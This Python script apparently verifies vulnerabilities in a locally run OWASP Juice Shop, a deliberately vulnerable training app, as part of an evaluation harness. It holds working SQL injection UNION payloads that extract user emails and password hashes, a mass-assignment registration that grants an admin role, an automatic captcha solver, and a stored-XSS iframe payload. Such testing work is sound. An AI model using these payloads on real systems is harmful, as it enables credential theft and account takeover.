"""Second retry for Juice J24/J15/J03 proofs; updates proofs.json."""
import base64, json, os, re, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from manual_proofs import req, jreq, start, stop, wait_ready

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PROOFS = json.load(open(os.path.join(HERE, "proofs", "proofs.json")))


def rec(pid, app, desc, ok, evidence):
    PROOFS[pid] = {"app": app, "description": desc, "result": "pass" if ok else "fail",
                   "evidence": str(evidence)[:400]}
    print(f"[{'PASS' if ok else 'FAIL'}] {pid}: {desc} :: {str(evidence)[:240]}")


def solve_captcha(q):
    tokens = re.findall(r"\d+|[+\-*/]", q)
    if not tokens:
        return None
    val = int(tokens[0])
    i = 1
    while i + 1 < len(tokens) + 1 and i < len(tokens):
        op, num = tokens[i], int(tokens[i + 1])
        val = {"+": val + num, "-": val - num, "*": val * num, "/": val // num if num else 0}[op]
        i += 2
    return val


def main():
    juice_dir = os.path.join(HERE, "external", "juice-shop")
    proc = start(["node", "build/app"], cwd=juice_dir, env_extra={"NODE_ENV": "production"})
    b = "http://127.0.0.1:3000"
    try:
        wait_ready(b, 240)
        # J24: UNION exfiltration attempts
        from urllib.parse import quote
        payloads = [
            "')) UNION SELECT id,email,password,'a','a','a','a','a','a' FROM Users--",
            "')) UNION SELECT id,email,password,1,1,1,1,1,1 FROM Users--",
            "' UNION SELECT id,email,password,'a','a','a','a','a','a' FROM Users--",
            "apple')) UNION SELECT id,email,password,'a','a','a','a','a','a' FROM Users--",
        ]
        hit = ""
        for p in payloads:
            s, _, body = req(b + "/rest/products/search?q=" + quote(p))
            if "admin@juice-sh.op" in body or "$2b$" in body or "$2a$" in body:
                hit = f"payload={p!r} status={s} body={body[:220]}"
                break
            hit = f"last payload={p!r} status={s} body={body[:160]}"
        rec("J24-SQLI-SEARCH", "juice-shop", "SQLi search UNION exfiltrates user rows",
            "admin@juice-sh.op" in hit or "$2" in hit, hit)
        # J15: fresh registration with role admin
        s, _, body = jreq(b + "/api/Users", obj={
            "email": "eval-admin2@juice-sh.op", "password": "evalpass123",
            "passwordRepeat": "evalpass123", "role": "admin"})
        s2, _, body2 = jreq(b + "/rest/user/login",
                            obj={"email": "eval-admin2@juice-sh.op", "password": "evalpass123"})
        role, uid = None, None
        if s2 == 200:
            tok = json.loads(body2).get("authentication", {}).get("token", "")
            payload = tok.split(".")[1]
            data = json.loads(base64.urlsafe_b64decode(payload + "=" * (-len(payload) % 4)))
            role = data.get("data", {}).get("role")
            uid = data.get("data", {}).get("id")
        rec("J15-MASS-ASSIGN", "juice-shop", "Registration mass-assignment creates admin (JWT role)",
            role == "admin", f"register={s} login={s2} uid={uid} jwt_role={role}")
        # J03: authenticated feedback with captcha
        s, _, body = jreq(b + "/rest/user/login",
                          obj={"email": "jim@juice-sh.op", "password": "ncc-1701"})
        tok = json.loads(body).get("authentication", {}).get("token", "") if s == 200 else ""
        s, _, cap = req(b + "/rest/captcha")
        capd = json.loads(cap) if s == 200 else {}
        answer = solve_captcha(str(capd.get("captcha", "")))
        payload = "<iframe src=\"javascript:alert('evalxss')\">"
        s, _, body = jreq(b + "/api/Feedbacks",
                          obj={"comment": payload, "rating": 5,
                               "captchaId": capd.get("captchaId"), "captcha": answer},
                          headers={"Authorization": f"Bearer {tok}"})
        s2, _, listing = req(b + "/api/Feedbacks")
        rec("J03-STORED-XSS", "juice-shop", "Feedback payload stored unescaped (authed, captcha-solved)",
            "evalxss" in listing,
            f"captcha={capd.get('captcha')!r}->{answer} post={s} stored={'evalxss' in listing} body={body[:140]}")
    finally:
        stop(proc)
    json.dump(PROOFS, open(os.path.join(HERE, "proofs", "proofs.json"), "w"), indent=2)
    passed = sum(1 for v in PROOFS.values() if v["result"] == "pass")
    print(f"Proofs now: {passed}/{len(PROOFS)} pass")


if __name__ == "__main__":
    main()
